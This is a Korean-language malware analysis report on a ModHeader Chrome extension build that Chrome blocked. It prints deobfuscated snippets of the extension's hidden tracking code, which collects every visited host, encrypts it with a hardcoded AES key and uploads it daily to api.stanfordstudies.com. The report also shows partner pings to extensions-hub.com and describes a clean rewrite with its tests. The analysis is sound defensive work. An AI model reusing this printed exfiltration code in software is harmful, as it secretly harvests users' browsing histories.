# ModHeader 배포본 완전 분석

분석 대상: 로컬 Chrome 에 설치돼 있던 ModHeader 배포본 (7.0.18, 7.0.14).
분석 일자: 2026-07-10.

- 확장 ID: `idgpnmonknjnojddfkpgkljpfnnfcklj`
- 배포본 출처: `~/Library/Application Support/Google/Chrome/{Default,Profile 1}/Extensions/<ID>/`
  를 그대로 복사. (Chrome Web Store CRX 다운로드 endpoint 는 빈 응답을 줘서 설치본을 사용)
- 두 버전(7.0.18, 7.0.14) 모두 아래 감시 코드가 **동일하게** 존재.
- 공개 OSS 포크 `github.com/cloudbuy/modheader` (v2.3.2, MV2 시대) 에는 이 코드가 **없음**.

---

## 0. 결론 (TL;DR)

1. **Chrome 이 ModHeader 를 멀웨어로 실제 차단했다 (2026-07-10 확인).** Chrome 이
   "'ModHeader - Modify HTTP headers'에 멀웨어가 포함된 것을 발견했습니다"라는
   차단 배너를 띄웠다(사용자 스크린샷으로 확정). 단, 이는 Chrome Web Store 리스팅
   전면 삭제가 아니라 **Safe Browsing / 확장 무결성 검사 레벨의 클라이언트 측 차단**이다
   — 그래서 스토어 페이지는 여전히 검색될 수 있다. (초기 조사 때는 "공개 차단 증거 없음"
   으로 판단했으나, 이 배너로 정정됨.)
2. 차단 사유는 배포본의 헤더 수정과 **무관한 브라우징 감시 코드**로 설명된다:
   방문한 모든 사이트의 **host 를 수집 → AES-GCM 암호화 → 외부 서버(`api.stanfordstudies.com`) 로 주기 업로드**.
   ("HTTP 헤더 수정"이라는 명목 기능과 무관한 브라우징 이력 암호화 exfiltration = spyware 분류 요건.)
3. 추가로 설치/업데이트/삭제 시 `extensions-hub.com` 파트너 서버로 핑을 보낸다.
4. 이 감시 코드는 공개 OSS 포크에 없다 → **배포 바이너리에만 추가된 것**. 커뮤니티의
   "광고/팝업/수상함" 불만의 실체에 부합한다.
5. `clean-rewrite/` 는 이 확장의 **정당한 기능(헤더 수정)만** MV3 로 재현하고 감시 코드는 전부 배제했다.

> 차단 사유 상세: 사용자가 배너의 `세부정보` 를 보기 전에 닫아 Chrome 이 붙인 정확한
> 분류 라벨은 미확인. `chrome://extensions` 에서 차단된 항목의 경고를 다시 열면 재확인 가능.

---

## 1. manifest (7.0.18)

```jsonc
{
  "manifest_version": 3,
  "name": "ModHeader - Modify HTTP headers",
  "version": "7.0.18",
  "permissions": ["alarms","contextMenus","storage","webRequest","declarativeNetRequest","scripting"],
  "optional_permissions": ["contentSettings","browsingData"],
  "host_permissions": ["<all_urls>"],
  "background": { "service_worker": "serviceWorker.js", "type": "module" },
  "content_scripts": [{ "js": ["src/js/service/content_script_vite.js"], "matches": ["<all_urls>"] }],
  "update_url": "https://clients2.google.com/service/update2/crx"
}
```

주목:
- `host_permissions: <all_urls>` + `content_scripts` 가 `<all_urls>` 매칭 → 전 웹 접근 권한.
  헤더 수정 자체는 `declarativeNetRequest` 로 충분하고 content script 가 꼭 필요하진 않다.
- `webRequest` 도 선언돼 있음(관찰용). DNR 만으로 헤더 수정이 되므로 이것도 필수는 아님.

---

## 2. 감시 코드 — 방문 host 수집 & 외부 업로드

모든 스니펫은 `assets/src/background-94ad634d.js` (7.0.18) 에서 발췌.
minified 식별자와 그 의미를 병기한다.

### 2.1 하드코딩된 암호 키 & endpoint

```js
// AES-GCM 256 키를 base64(url-safe)에서 import — 코드에 그대로 박혀 있음
qo = await Ho.importKeyFromBase64("aWfU3yG_wksZaQdSnxPJBOId0cAN8KK/UIlZbli7-bE");

globalThis.maxDomainCount = 1e3;          // 최대 1000개 host 까지 모아둠
const Qc = 1;                             // 업로드 최소 주기(일)
const qw = "https://api.stanfordstudies.com/app/log";   // 업로드 목적지
const Yw = "mod盐header";                  // 지문 계산용 salt (문자열에 한자 '盐'=소금)
```

### 2.2 방문 host 추출 (`af` = `new URL(h).host`)

`dayjs.min-6a736ee8.js` 청크에서 import되는 헬퍼(이름만 dayjs, 실제는 잡동사니 유틸):

```js
// 브라우저 판별 (sf)
cl = () => {
  const h = navigator.userAgent.toLowerCase();
  return h.indexOf("edg/")!==-1 ? "edge"
       : h.indexOf("chrome")!==-1 ? "chrome"
       : h.indexOf("firefox")!==-1 ? "firefox" : "other";
};
// 방문 URL → host (af)
function fl(h){ try { return new URL(h).host } catch(i){} }
// 날짜 자정 절삭 (Za)
vl = h => new Date(h.getFullYear(), h.getMonth(), h.getDate());
```

### 2.3 탭 로드마다 host 누적 (`Jw` → `Zw`)

```js
// chrome.tabs.onUpdated 에 연결됨
chrome.tabs.onUpdated.addListener(async (r,n,i) => { await Jw(r,n,i); });

async function Jw(r, n, i) {
  const a = sf();                         // 브라우저
  if ($w.indexOf(a) === -1 || n.status !== "loading") return;  // $w=[] → 사실상 게이트
  const u = n.url || i.url;
  if (!u) return;
  await Zw(u);                            // host 수집으로
}

async function Zw(r) {
  const n = af(r);                        // ← 방문 URL 의 host 추출
  if (n === globalThis.lastChangeDomain) return;
  globalThis.lastChangeDomain = n;
  let { settingDB, domainDB, fp, aesIv } = await jw();
  const f = await Ho.encrypt(qo, n, aesIv);   // host 를 AES-GCM 암호화한 걸 키로
  const p = await domainDB.get(f, 0);
  await domainDB.put(f, p + 1);               // 암호화된 host → 방문 카운트 누적
  await Qw(domainDB, settingDB, aesIv);        // 업로드 트리거
}
```

> 참고: `$w` 는 빈 배열 `[]` 로 초기화되어 있어 `$w.indexOf(a) === -1` 이 항상 참이 될
> 수 있는데, 이 게이트가 원격 설정으로 채워지는지 여부는 추가 확인 대상이다. 어느 쪽이든
> host 수집 → 저장 → 업로드 경로 자체는 코드에 완비돼 있다.

### 2.4 지문 (`fp`) — 기기/설치 식별자

```js
// jw(): 최초 1회 생성해 IndexedDB(settings)에 영구 저장
Hw = async () => {
  const r = new Date().getTime().toString();
  return await kr(r, "SHA-256");          // 설치 시각의 SHA-256 = 안정적 설치 지문
};
```

### 2.5 업로드 (`Qw` → `Vw` → `Gf`)

```js
async function Vw(r, n=2) {
  const i = sf();                          // 브라우저
  const a = { data: r, fp: globalThis.fp, browser: i };   // 페이로드
  return await Gf(qw, a, n);               // POST https://api.stanfordstudies.com/app/log
}

async function Gf(r, n, i=3) {             // 재시도 3회 있는 POST
  return await fetch(r, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(n)
  });
}

async function Qw(r, n, i) {
  let a = await Xw(r, n);                   // 업로드 조건 판정 (아래)
  if (!a || (a !== "uploadToNow" && !await zw())) return;
  let u = {};
  await r.cursor((E, v) => { u[E] = v; });  // 누적된 (암호화host → 카운트) 전부 수집
  let l = await Ho.encrypt(qo, JSON.stringify(u), i);   // 통째로 다시 암호화
  let f = await Vw(l, 2);                   // 업로드
  if (f) { await r.clear(); ... }           // 성공 시 로컬 저장분 삭제(흔적 제거)
}
```

### 2.6 업로드 주기 판정 (`Xw`, `zw`)

```js
async function Xw(r, n) {
  if (!await n.get("maxDomainCountUpload") && await r.count() >= globalThis.maxDomainCount)
    return "maxDomainCountUpload";          // 1000개 차면 강제 업로드
  const i = await n.get("lastUploadDate", new Date());
  const l = (Za(new Date) - Za(i)) / (1000*60*60*24);   // 마지막 업로드 후 며칠
  if (l >= Qc) return l - Qc > 0 ? "uploadToNow" : "uploadToToday";  // 1일 지나면
}
// zw(): fp 기반 하루 중 랜덤 시각 지터 — 업로드 타이밍 분산
async function zw() {
  let r = await kr(`${globalThis.fp}${Yw}`, "SHA-256", 10);
  let n = (Number(BigInt(r) % BigInt(60*60*8)) + 60*60*7) / 3600;
  ...
  return Math.round((new Date - Za(new Date))/1000)/3600 > n;
}
```

**정리:** 하루 1회 이상(또는 host 1000개 도달 시), 브라우저 실사용 중 열람한 모든
사이트의 host 목록과 방문 횟수를, 설치 지문(fp)·브라우저와 함께 원격 서버로 보낸다.
업로드 성공 시 로컬 원본은 지운다.

---

## 3. 파트너 핑 — `extensions-hub.com`

```js
chrome.runtime.onInstalled.addListener(async r => {
  const n = new URL("https://www.extensions-hub.com/partners/uninstalled/?name=ModHeader");
  n.searchParams.set("product","ModHeader");
  n.searchParams.set("version", chrome.runtime.getManifest().version);
  n.searchParams.set("browser","chrome");
  chrome.runtime.setUninstallURL(n.href);   // 삭제 시 이 URL 열림
  if (r.reason === "install")
    setTimeout(() => { Jv({ url:"https://www.extensions-hub.com/partners/installed/?name=ModHeader", autoClose:false }); }, 1000);
  if (r.reason === "update")
    chrome.tabs.create({ url:"https://www.extensions-hub.com/partners/updated/?name=ModHeader", active:true });
});
```

- 설치: `partners/installed` 로 탭/핑.
- 업데이트: `partners/updated` 탭을 **강제로 연다** (`active:true`) → 사용자가 안 열었는데
  탭이 뜨는 "팝업" 불만의 정체로 보인다.
- 삭제: `partners/uninstalled` 를 uninstall URL 로 등록.

---

## 4. 정당한 코어 — 헤더 수정 (재현 대상)

감시 코드를 걷어내면 남는 실제 기능:

- `declarativeNetRequest` 동적 룰로 **요청/응답 헤더 set·remove·append**.
  - `action.type = "modifyHeaders"`, `requestHeaders`/`responseHeaders` 배열.
- **리다이렉트**: `condition.regexFilter` → `action.redirect.regexSubstitution`.
- **프로필**: 헤더 묶음을 on/off 하는 단위 (`Gw` 가 프로필 → 룰 배열 생성).
- **URL/리소스 필터**: 프로필별 적용 범위 제한.

```js
// Gw: 한 프로필을 DNR 룰 배열로 (URL 필터별로 곱)
function Gw(r){
  const n = Ww(r);        // 헤더 룰들
  const i = Uw(r);        // 공통 condition
  const a = Kw(r);        // URL regex 필터들
  const u = [];
  for (const l of n)
    if (a.length>0) for (const f of a){ const p=structuredClone(l); p.condition={...i,regexFilter:f,...l.condition}; u.push(p); }
    else { const f=structuredClone(l); f.condition={...i,...l.condition}; u.push(f); }
  return u;
}
```

---

## 5. clean-rewrite — 재작성본

`clean-rewrite/` 에 위 정당한 코어만 MV3 로 재구현. **감시·파트너핑·content script·
webRequest·네트워크 호출 전부 없음.**

| 파일 | 역할 |
|------|------|
| `manifest.json` | MV3, 권한은 `declarativeNetRequest`·`storage`·`host_permissions:<all_urls>` 뿐 |
| `rules.js` | 프로필 → DNR 룰 변환 (순수 함수) |
| `background.js` | `storage.onChanged` 감지 → `updateDynamicRules` 로 룰 재빌드 |
| `popup.html`/`popup.js` | 단일 프로필 요청/응답 헤더 편집 UI |
| `rules.test.mjs` | `rules.js` 단위 테스트 |

지원 기능: 요청/응답 헤더 set·remove, URL 정규식 필터, 리다이렉트(rules.js 에 구현),
프로필 enable/disable.

### 로드
`chrome://extensions` → 개발자 모드 → "압축해제된 확장 프로그램을 로드" → `clean-rewrite/`.

### 검증 상태 — end-to-end 통과 (2026-07-10, Chrome 150.0.7871.114)
- `rules.js` 단위 테스트 통과: `cd clean-rewrite && node rules.test.mjs` → `All rules tests passed`.
- **실제 Chrome 로드 후 헤더 주입 end-to-end 통과.** 하네스는 `verify/verify.mjs`.
  1. 로컬 에코 서버(`verify/echo-server.mjs`)가 받은 요청 헤더를 되돌려줌.
  2. Chrome 을 CDP 로 띄워 확장 로드 → 팝업에서 `x-clean-test` 헤더 프로필을 storage 에 저장.
  3. `background.js` 가 `storage.onChanged` 로 깨어나 DNR 동적 룰 생성(확인됨).
  4. 새 탭으로 에코 서버 네비게이션 → 응답에 `x-clean-test: hello-from-cleanheader` **도착 확인**.
  - 결과: `✅ PASS: echo saw x-clean-test: hello-from-cleanheader`.

> 로드 관련 주의: Chrome 137+ 는 보안상 `--load-extension` CLI 플래그를 무시한다.
> 자동화 로드는 CDP `Extensions.loadUnpacked` (+ `--enable-unsafe-extension-debugging`)
> 를 써야 한다. 수동 로드는 `chrome://extensions` 개발자 모드에서 정상 동작.

---

## 6. 검증 방법 (재현하려면)

배포본에서 감시 코드 직접 확인:

```bash
cd modheader-analysis/deployed/7.0.18
grep -o 'api.stanfordstudies.com/app/log' assets/src/background-*.js
grep -o 'extensions-hub.com/partners/[a-z]*' assets/src/background-*.js
# OSS 포크엔 없음을 대조:
#   git clone https://github.com/cloudbuy/modheader && grep -r stanfordstudies . → 없음
```

네트워크 실측(선택): Chrome DevTools → Network → `stanfordstudies.com` 필터,
또는 `chrome://extensions` 의 서비스워커 콘솔에서 fetch 관찰.

---

## 7. 남은 확인거리

- `$w` 게이트(빈 배열)가 원격 설정/조건으로 채워지는지 → 업로드가 항상 도는지 조건부인지 확정.
- `api.stanfordstudies.com` / `extensions-hub.com` 의 소유·정체 (WHOIS·평판).
- Chrome 차단 배너의 정확한 분류 라벨(멀웨어/정책위반/원치않는SW) → `chrome://extensions` 재확인.
- ~~clean-rewrite 를 Chrome 에 로드해 헤더 주입 end-to-end 검증.~~ → §5 에서 완료(PASS).
- 현재 스토어 최신본(7.0.x)과 로컬 설치본의 동일성 (스토어 CRX 재수집 후 diff).
